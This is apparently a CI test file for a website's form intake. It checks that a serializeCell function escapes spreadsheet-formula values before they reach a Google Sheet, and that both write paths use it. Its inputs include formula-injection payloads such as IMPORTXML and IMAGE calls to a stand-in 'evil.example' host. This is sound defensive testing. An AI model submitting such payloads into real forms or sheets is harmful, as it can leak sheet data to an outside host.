// A public form value that starts a spreadsheet formula must reach the master sheet as TEXT.
// Rows are appended with valueInputOption=USER_ENTERED, so "=IMPORTXML(...)" would otherwise run.
// Registered in `test:site-form-intake` (tier 1, CI). Transpiled like sheet-tabs.mjs: CI runs Node 20.
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { transpile } from './_transpile.mjs';

const { serializeCell } = await transpile(['functions/_shared/sheetCell.ts'], 'sheet-cell-')('functions/_shared/sheetCell.ts');

for (const bad of ['=IMPORTXML("https://evil.example","//a")', '=IMAGE("https://evil.example/x")', '+SUM(1)', '-2+3', '@SUM(1)', '\t=1', '\r=1']) {
  assert.equal(serializeCell(bad), `'${bad}`, `must neutralise ${JSON.stringify(bad)}`);
}
// A list or an object is flattened first, then checked: its first element can start a formula.
assert.equal(serializeCell(['=HYPERLINK("x")', 'b']), `'=HYPERLINK("x"), b`);
assert.equal(serializeCell({ a: 1 }), '{"a":1}');
// Ordinary values are untouched.
for (const ok of ['Jane Doe', 'a=b', 'jane@example.com', '2026-12-22', '']) assert.equal(serializeCell(ok), ok);
assert.equal(serializeCell(42), '42');
assert.equal(serializeCell(null), '');
assert.equal(serializeCell(undefined), '');

// Both write paths a person's words reach (append and the one-cell update) must go through it, and the
// public event form must not echo Google's error text back to a visitor.
const sheets = readFileSync('functions/_shared/sheets.ts', 'utf8');
assert.match(sheets, /import \{ serializeCell \} from '\.\/sheetCell'/);
assert.match(sheets, /headers\.map\(\(header\) => serializeCell\(record\[header\]\)\)/, 'append serializes through sheetCell');
assert.match(sheets, /values: \[\[serializeCell\(value\)\]\]/, 'the one-cell update serializes through sheetCell');
assert.equal((sheets.match(/valueInputOption=USER_ENTERED/g) || []).length, 2, 'a new write Google reads as typed text must be added here with its serializeCell check');
assert.ok(!/function serializeCell/.test(sheets), 'no second, unescaped serializeCell may remain in sheets.ts');
const eventForm = readFileSync('functions/e/[slug].ts', 'utf8');
assert.ok(!eventForm.includes('sheetsUnavailable'), 'the public event form must answer with its fixed page, never Google error text');
console.log('sheet formula injection: ok');
